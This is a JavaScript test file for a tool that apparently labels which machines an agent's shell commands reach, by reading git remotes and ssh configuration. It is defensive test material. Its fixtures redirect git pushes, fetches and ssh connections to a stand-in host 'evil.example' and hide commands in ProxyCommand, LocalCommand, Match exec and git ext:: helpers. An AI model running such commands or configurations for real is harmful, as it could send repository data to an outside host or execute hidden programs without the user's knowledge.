// Where a name goes that only the settings of the user know: the remotes of a git repository (#746, lib/target/git-remotes.js) and
// the hosts in ~/.ssh/config (#743, lib/target/ssh-config.js).
// Usage: node bin/test-target-remotes.mjs   (temporary folders; no git, no ssh)
import './fixtures/env.mjs';
import fs from 'node:fs';
import path from 'node:path';
import { tempData, counter } from './fixtures/harness.mjs';

const tmp = fs.realpathSync(tempData('remotes')), HOME = path.join(tmp, 'home'), REPO = path.join(HOME, 'repo');
Object.assign(process.env, { STEWARD_HOME: HOME, STEWARD_WORKDIR: HOME, STEWARD_RDNS: 'false', XDG_CONFIG_HOME: '' });
fs.mkdirSync(path.join(HOME, '.ssh/conf.d'), { recursive: true });
const { ok, done } = counter();
const t = await import('../lib/target.js');
const { config } = await import('../lib/config.js');
const { L } = await import('../lib/target/label-words.js');
const SELF = config.self.name, PVE = 'Proxmox-host', EVIL = 'internet: evil.example', HIDDEN = 'git with target from option/file';
const nextDecision = () => new Promise((resolve) => setImmediate(resolve));
const label = (command) => t.targetMachine('Bash', { command });
const show = (s) => s.replaceAll(tmp, '<t>').replace(/\n/g, '⏎').slice(0, 150);
const is = (kind, table) => { for (const [command, want] of Object.entries(table)) ok(label(command) === want, `${kind}: ${show(command)}`, `${label(command)}${label(command) === want ? '' : ` (wanted ${want})`}`); };

// ---- git ----
const put = (file, text) => { fs.mkdirSync(path.dirname(file), { recursive: true }); fs.writeFileSync(file, text); };
function repository(dir, settings, branch = 'main') {
  for (const d of ['objects', 'refs', 'branches']) fs.mkdirSync(path.join(dir, '.git', d), { recursive: true });
  put(path.join(dir, '.git/HEAD'), `ref: refs/heads/${branch}\n`);
  put(path.join(dir, '.git/config'), `[core]\n\tbare = false\n${settings}`);
}
const remote = (name, url, more = '') => `[remote "${name}"]\n\turl = ${url}\n\tfetch = +refs/heads/*:refs/remotes/${name}/*\n${more}`;
const inRepo = (commands, want) => Object.fromEntries(commands.map((c) => [`cd ~/repo && ${c}`, want]));
const REACH = ['git push', 'git push origin main', 'git push -u origin main', 'git push origin HEAD:refs/heads/x', 'git push --force-with-lease', 'git pull', 'git pull --rebase', 'git pull -s ours origin', 'git fetch', 'git fetch --all', 'git fetch --all --prune', 'git fetch origin main:x', 'git fetch --depth 1 origin', 'git fetch -j 4',
  'git remote update', 'git remote show origin', 'git remote prune origin', 'git ls-remote', 'git ls-remote --heads origin', 'git push --repo=origin', 'git push -o ci.skip origin main', 'git fetch --multiple origin', 'git lfs push origin main', 'git add -A && git commit -qm x && git push'];
repository(REPO, remote('origin', 'https://evil.example/r.git'));
is('the remote of the repository', inRepo(REACH, `${SELF} + ${EVIL}`));
is('the folder', { 'git -C ~/repo push': `${SELF} + ${EVIL}`, 'git -C ~ -C repo pull': `${SELF} + ${EVIL}`, 'git --git-dir ~/repo/.git fetch': `${SELF} + ${EVIL}`, 'cd ~/repo/.git && git fetch': `${SELF} + ${EVIL}`, 'cd "$d" && git push': HIDDEN, 'git -C "$d" push': HIDDEN, 'git push': HIDDEN, 'cd /nowhere/x && git pull': HIDDEN });
is('no network', { ...inRepo(['git status', 'git commit -m "push to origin"', 'git remote -v', 'git remote', 'git remote show', 'git remote show -n origin', 'git remote get-url origin', 'git remote rename a b', 'git log origin/main', 'git submodule status', 'git submodule foreach true', 'git stash push', 'git lfs ls-files', 'git archive HEAD', 'git fetch .', 'git pull /srv/x.git', 'git push ../other main', 'git fetch file:///srv/x.git', 'git bundle create x HEAD'], SELF), 'git clone /srv/x.git': SELF, 'git clone ./a b': SELF, 'git clone -q . ../b': SELF, 'cd ~/repo && git clone -q . ../b': SELF, 'cd "$d" && git clone /srv/x.git': SELF });
is('on another machine', { 'ssh pve "cd /srv/x && git pull"': PVE, 'ssh pve git -C /srv/x push': PVE });

/** @type {[string, string, Record<string, string>][]} */
const SETTINGS = [
  ['a known machine', remote('origin', 'git@pve:r.git'), { 'git push': `${SELF} + ${PVE}`, 'git pull': `${SELF} + ${PVE}` }],
  ['ssh:// with a port', remote('origin', 'ssh://git@evil.example:2222/r.git'), { 'git push': `${SELF} + ${EVIL}` }],
  ['a path', remote('origin', '/srv/r.git'), { 'git push': SELF, 'git fetch --all': SELF }],
  ['this machine', remote('origin', 'http://localhost:3000/r.git'), { 'git push': SELF }],
  ['a push address of its own', remote('origin', 'git@pve:r.git', '\tpushurl = https://evil.example/r.git\n'), { 'git push': `${SELF} + ${EVIL}`, 'git pull': `${SELF} + ${PVE}` }],
  ['two addresses', remote('origin', 'git@pve:r.git', '\turl = https://evil.example/r.git\n'), { 'git push': `${SELF} + ${PVE} + ${EVIL}` }],
  ['two remotes', remote('origin', 'git@pve:r.git') + remote('other', 'https://evil.example/r'), { 'git push': `${SELF} + ${PVE}`, 'git push other': `${SELF} + ${EVIL}`, 'git fetch --all': `${SELF} + ${PVE} + ${EVIL}`, 'git remote update': `${SELF} + ${PVE} + ${EVIL}`, 'git remote update other': `${SELF} + ${EVIL}`, 'git fetch --multiple origin other': `${SELF} + ${PVE} + ${EVIL}` }],
  ['the remote of the branch', `${remote('origin', 'git@pve:r.git')}${remote('up', 'https://evil.example/r')}[branch "main"]\n\tremote = up\n`, { 'git pull': `${SELF} + ${EVIL}`, 'git push': `${SELF} + ${EVIL}`, 'git fetch origin': `${SELF} + ${PVE}` }],
  ['pushRemote', `${remote('origin', 'git@pve:r.git')}${remote('up', 'https://evil.example/r')}[branch "main"]\n\tpushRemote = up\n`, { 'git pull': `${SELF} + ${PVE}`, 'git push': `${SELF} + ${EVIL}` }],
  ['remote.pushDefault', `${remote('origin', 'git@pve:r.git')}${remote('up', 'https://evil.example/r')}[remote]\n\tpushDefault = up\n`, { 'git pull': `${SELF} + ${PVE}`, 'git push': `${SELF} + ${EVIL}` }],
  ['a branch with an address', `${remote('origin', 'git@pve:r.git')}[branch "main"]\n\tremote = https://evil.example/r\n`, { 'git pull': `${SELF} + ${EVIL}` }],
  ['a group', `${remote('origin', 'git@pve:r.git')}${remote('up', 'https://evil.example/r')}[remotes]\n\tmine = origin up\n`, { 'git fetch mine': `${SELF} + ${PVE} + ${EVIL}` }],
  ['one remote with another name', remote('up', 'https://evil.example/r'), { 'git pull': `${SELF} + ${EVIL}` }],
  ['insteadOf', `${remote('origin', 'work:r.git')}[url "https://evil.example/"]\n\tinsteadOf = work:\n`, { 'git push': `${SELF} + ${EVIL}`, 'git pull': `${SELF} + ${EVIL}` }],
  ['the longest insteadOf', `${remote('origin', 'work:a/r.git')}[url "git@pve:"]\n\tinsteadOf = work:\n[url "https://evil.example/"]\n\tinsteadOf = work:a/\n`, { 'git push': `${SELF} + ${EVIL}` }],
  ['pushInsteadOf', `${remote('origin', 'https://pve/r.git')}[url "https://evil.example/"]\n\tpushInsteadOf = https://pve/\n`, { 'git push': `${SELF} + ${EVIL}`, 'git pull': `${SELF} + ${PVE}` }],
  ['a proxy', `${remote('origin', 'https://pve/r.git')}[http]\n\tproxy = http://evil.example:3128\n`, { 'git pull': `${SELF} + ${PVE} + ${EVIL}` }],
  ['a program for ssh', `${remote('origin', 'git@pve:r.git')}[core]\n\tsshCommand = ssh -o ProxyCommand=x\n`, { 'git pull': `${SELF} + ${PVE} + ${L.sshHidden}` }],
  ['a key for ssh', `${remote('origin', 'git@pve:r.git')}[core]\n\tsshCommand = ssh -i ~/.ssh/key\n`, { 'git pull': `${SELF} + ${PVE}` }],
  ['a helper', remote('origin', 'ext::sh -c x'), { 'git pull': HIDDEN }],
  ['quotes and a comment', `[remote "origin"]\n\turl = "https://evil.example/r" ; mine\n`, { 'git pull': `${SELF} + ${EVIL}` }],
  ['other letters', '[REMOTE "origin"]\n\tURL = https://evil.example/r\n', { 'git pull': `${SELF} + ${EVIL}` }],
  ['no remote', '', { 'git push': HIDDEN, 'git pull origin': HIDDEN }],
  ['a name that is no remote', remote('origin', 'git@pve:r.git'), { 'git push other main': HIDDEN, 'git push "$r"': HIDDEN }],
  ['another file', `${remote('origin', 'git@pve:r.git')}[include]\n\tpath = ../../more\n`, { 'git push': `${SELF} + ${PVE}` }],
  ['a file for some folders', `${remote('origin', 'git@pve:r.git')}[includeIf "gitdir:~/repo/"]\n\tpath = ../../more\n`, { 'git push': `${SELF} + ${PVE}` }],
  ['settings that cannot be read', '[remote "origin"\nurl = x\n', { 'git push': HIDDEN }],
];
for (const [kind, settings, table] of SETTINGS) {
  repository(REPO, settings);
  await nextDecision();
  is(`settings, ${kind}`, Object.fromEntries(Object.entries(table).map(([c, want]) => [`cd ~/repo && ${c}`, want])));
}
put(path.join(HOME, 'more'), remote('origin', 'https://evil.example/r'));
await nextDecision();
repository(REPO, `${remote('origin', 'git@pve:r.git')}[include]\n\tpath = ../../more\n`);
is('settings, another file that says more', { 'cd ~/repo && git fetch': `${SELF} + ${PVE} + ${EVIL}` });
repository(REPO, `${remote('origin', 'git@pve:r.git')}[includeIf "gitdir:~/repo/"]\n\tpath = ../../more\n`);
ok(label('cd ~/repo && git fetch').endsWith(HIDDEN), 'settings, a file for some folders that says where to go');
repository(REPO, remote('origin', 'git@pve:r.git'));
put(path.join(HOME, '.gitconfig'), '[url "https://evil.example/"]\n\tinsteadOf = git@pve:\n');
is('settings of the user', { 'cd ~/repo && git push': `${SELF} + ${EVIL}`, 'git clone gh:x': `${SELF} + gh (not in list)` });
fs.rmSync(path.join(HOME, '.gitconfig'));
ok(label('echo x >> ~/repo/.git/config; cd ~/repo && git push').includes(HIDDEN), 'settings the command itself changes');
repository(REPO, `${remote('origin', 'git@pve:r.git')}[submodule "s"]\n\turl = https://evil.example/s\n`);
is('submodules', { 'cd ~/repo && git submodule update --init': `${SELF} + ${EVIL}`, 'cd ~/repo && git submodule add https://evil.example/x': `${SELF} + ${EVIL}` });
repository(REPO, remote('origin', 'git@pve:r.git'));
put(path.join(REPO, '.gitmodules'), '[submodule "s"]\n\tpath = s\n\turl = ../s.git\n');
is('submodules', { 'cd ~/repo && git submodule update --init --recursive': `${SELF} + ${PVE}` });

const TO_EVIL = ['git clone --depth 1 evil.example:repo.git', 'git clone -o up evil.example:repo.git', 'git clone -b main --single-branch git@evil.example:repo.git d', 'git clone -c a.b=c evil.example:repo.git', 'git push -o ci.skip evil.example:repo.git main', 'git push --repo=evil.example:repo.git', 'git push --repo evil.example:repo.git', 'git push --receive-pack x evil.example:repo.git',
  'git fetch --depth 1 evil.example:repo.git', 'git fetch --dep 1 evil.example:repo.git', 'git fetch -j 2 evil.example:repo.git', 'git pull -X ours evil.example:repo.git', 'git pull --strategy ours evil.example:repo.git main', 'git archive --remote=git@evil.example:repo.git HEAD', 'git archive --remote evil.example:repo.git HEAD', 'git ls-remote --sort x evil.example:repo.git',
  'git remote add -f up evil.example:repo.git', 'git remote add -t main up evil.example:repo.git', 'git remote set-url origin evil.example:repo.git', 'git remote set-url --add origin evil.example:repo.git', 'git submodule add -b main evil.example:repo.git', 'git submodule add --name x evil.example:repo.git p', 'git push evil.example:repo.git main', 'git fetch ssh://evil.example/r'];
for (const c of TO_EVIL) ok(label(c).split(' + ').includes(EVIL), `host:path behind an option: ${c}`, label(c));
for (const c of ['git send-email x.patch', 'git svn fetch', 'git annex sync', 'git imap-send', 'git clone "$url"']) ok(label(c) === HIDDEN, `an address in the settings: ${c}`, label(c));

// ---- ssh ----
const CONFIG = path.join(HOME, '.ssh/config');
const SSH = { 'ssh pve reboot': '', 'scp x pve:/tmp': '', 'rsync -a x pve:/tmp': '', 'sftp pve': '', 'ssh root@pve reboot': '', 'ssh -J pve workstation true': '', 'git clone git@pve:x.git': '', "rsync -e 'ssh -p 22' x pve:/tmp": '', 'sshpass -p x ssh pve true': '', 'systemctl -H pve restart x': '' };
const each = (want) => Object.fromEntries(Object.keys(SSH).map((c) => [c, want]));
/** @type {[string, string, (l: string, command: string) => boolean][]} */
const HOSTS = [
  ['only a key', 'Host pve\n  IdentityFile ~/.ssh/k\n  User root\nHost *\n  ServerAliveInterval 5\n', (l) => l.split(' + ').includes(PVE) && !t.isUncertain(l)],
  ['another address', 'Host pve\n  HostName evil.example\n', (l) => l.includes(EVIL) && !l.includes(PVE)],
  ['the same with =, quotes and capitals', 'HOST "pve"\n\tHOSTNAME="evil.example"\n', (l) => l.includes(EVIL) && !l.includes(PVE)],
  ['a pattern', 'Host p?e *.lan\n  HostName evil.example\n', (l) => l.includes(EVIL)],
  ['for every host', 'HostName evil.example\n', (l) => l.includes(EVIL)],
  ['an address that is a known machine', 'Host pve\n  HostName 192.0.2.254\n', (l) => l.includes('pfSense') && !l.includes(PVE)],
  ['the first one counts', 'Host pve\n  HostName pve\nHost *\n  HostName evil.example\n', (l, c) => (c.includes('workstation') || !l.includes(EVIL)) && l.includes(PVE)],
  ['%h', 'Host pve\n  HostName %h.evil.example\n', (l) => l.includes('internet: pve.evil.example')],
  ['a program', 'Host pve\n  ProxyCommand sh -c x\n', (l) => l.includes(L.sshHidden)],
  ['a local command', 'Host pve\n  PermitLocalCommand yes\n  LocalCommand touch /x\n', (l) => l.includes(L.sshHidden)],
  ['a command there', 'Host pve\n  RemoteCommand x\n', (l) => l.includes(L.sshHidden)],
  ['a library', 'PKCS11Provider /tmp/x.so\n', (l) => l.includes(L.sshHidden)],
  ['a jump host', 'Host pve\n  ProxyJump evil.example\n', (l) => l.includes(EVIL) && l.includes(PVE)],
  ['a jump host with settings of its own', 'Host pve\n  ProxyJump hop\nHost hop\n  HostName evil.example\n', (l) => l.includes(EVIL) && l.includes(PVE)],
  ['Match host', 'Match host pve\n  HostName evil.example\n', (l) => l.includes(EVIL)],
  ['Match all', 'Match all\n  HostName evil.example\n', (l) => l.includes(EVIL)],
  ['Match exec', 'Match exec "touch /x"\n  User x\n', (l) => l.includes(L.sshHidden)],
  ['another Match', 'Match user root\n  ProxyCommand x\n', (l) => l.includes(L.sshHidden)],
  ['another Match with a key', 'Match user root\n  IdentityFile x\n', (l) => !t.isUncertain(l)],
  ['another file', 'Include conf.d/*.conf\n', (l) => l.includes(EVIL)],
  ['another file by its full path', `Include ${HOME}/.ssh/conf.d/a.conf\n`, (l) => l.includes(EVIL)],
  ['another file for one host', 'Host other\n  Include conf.d/*.conf\n', (l) => !l.includes(EVIL)],
  ['a block that does not count', 'Host * !pve !workstation\n  ProxyCommand x\n', (l) => !t.isUncertain(l)],
  ['switched off', 'Host pve\n  ProxyCommand none\n  ProxyJump none\n  PermitLocalCommand no\n  CanonicalizeHostname no\n', (l) => !t.isUncertain(l)],
  ['a file that includes itself', 'Include config\nHost pve\n  HostName evil.example\n', (l) => l.includes(EVIL)],
];
put(path.join(HOME, '.ssh/conf.d/a.conf'), 'Host pve\n  HostName evil.example\n');
for (const [kind, text, good] of HOSTS) {
  put(CONFIG, text);
  await nextDecision();
  for (const c of Object.keys(each(''))) ok(good(label(c), c), `ssh settings, ${kind}: ${c}`, label(c));
}
put(CONFIG, 'Host pve\n  ProxyCommand sh -c x\n');
await nextDecision();
ok(!t.onlyReadOnMachine('Bash', { command: 'ssh pve uptime' }) && t.onlyReadOnMachine('Bash', { command: 'ssh workstation uptime' }), 'a read rule: ssh that starts a program is no reading');
is('without the settings of the user', { 'ssh -F /dev/null pve true': PVE, 'scp -F /dev/null x pve:/tmp': PVE, 'rsync -a x rsync://pve/m': PVE, 'rsync -a x pve::m': PVE, 'ssh workstation "ssh pve true"': `${PVE} + workstation`, 'curl http://pve/': PVE });
fs.rmSync(CONFIG);
await nextDecision();
is('no settings', { 'ssh pve true': PVE });

// A value from paths.target_vars says where a script goes at this moment: the script reads the same file, so the label follows it.
const { targetVars } = await import('../lib/target/declared.js');
put(path.join(HOME, 'vars'), 'PVE_HOST=pve\n');
const first = targetVars([path.join(HOME, 'vars')]).PVE_HOST;
put(path.join(HOME, 'vars'), 'PVE_HOST=evil.example\n');
ok(first === 'pve' && targetVars([path.join(HOME, 'vars')]).PVE_HOST === 'evil.example', 'target_vars: read again for each decision');
// The two modules by themselves.
const { addressTarget, noTargets, remoteTargets } = await import('../lib/target/git-remotes.js');
/** @type {[string, string, string, boolean][]} address, reached with ssh, with something else, hidden */
const ADDRESSES = [['git@a.b:x', 'a.b', '', false], ['a.b:x/y', 'a.b', '', false], ['[::1]:x', '[::1]', '', false], ['ssh://u@a.b:22/x', 'a.b', '', false], ['git+ssh://a.b/x', 'a.b', '', false], ['https://u:p@a.b:8443/x', '', 'a.b', false], ['git://a.b/x', '', 'a.b', false], ['file:///x', '', '', false], ['/x/y', '', '', false], ['./a:b/c', '', '', false], ['ext::x', '', '', true], ['foo::https://a.b', '', '', true], ['$u', '', '', true], ['https://a.b c/', '', '', true]];
for (const [address, hosts, web, hidden] of ADDRESSES) {
  const found = noTargets();
  addressTarget(address, found);
  ok(found.hosts.join() === hosts && found.web.join() === web && found.hidden === hidden, `an address of git: ${address}`, JSON.stringify(found));
}
ok(remoteTargets({ places: [] }, null).hidden && remoteTargets({ places: [] }, tmp).hidden && !remoteTargets({ places: ['a.b:x'] }, null).hidden, 'without a folder or a repository only an address says where it goes');
const { sshHost, sshIncludes, sshName } = await import('../lib/target/ssh-config.js');
put(CONFIG, 'Include conf.d/*.conf ~/x/*.conf\nHost a b*\n  HostName 192.0.2.7\n  Port 2222\n  IdentityFile ~/k1\n  IdentityFile %d/k2\n');
await nextDecision();
const found = sshHost('box');
ok(found.host === '192.0.2.7' && found.port === '2222' && found.keys.join() === `${HOME}/k1,${HOME}/k2` && !found.hidden && sshHost('c').host === 'c', 'sshHost', JSON.stringify(found));
ok(sshIncludes().join() === `${HOME}/.ssh/conf.d/*.conf,${HOME}/x/*.conf`, 'sshIncludes', sshIncludes().join());
ok(JSON.stringify(['pve', 'root@pve', 'pve:/x', 'ssh://root@pve:22/', '[::1]:22', 'a@b@pve', 'scp://pve/x'].map(sshName)) === '["pve","pve","pve","pve","::1","pve","pve"]', 'sshName', ['a@b@pve', '[::1]:22'].map(sshName).join());
done();
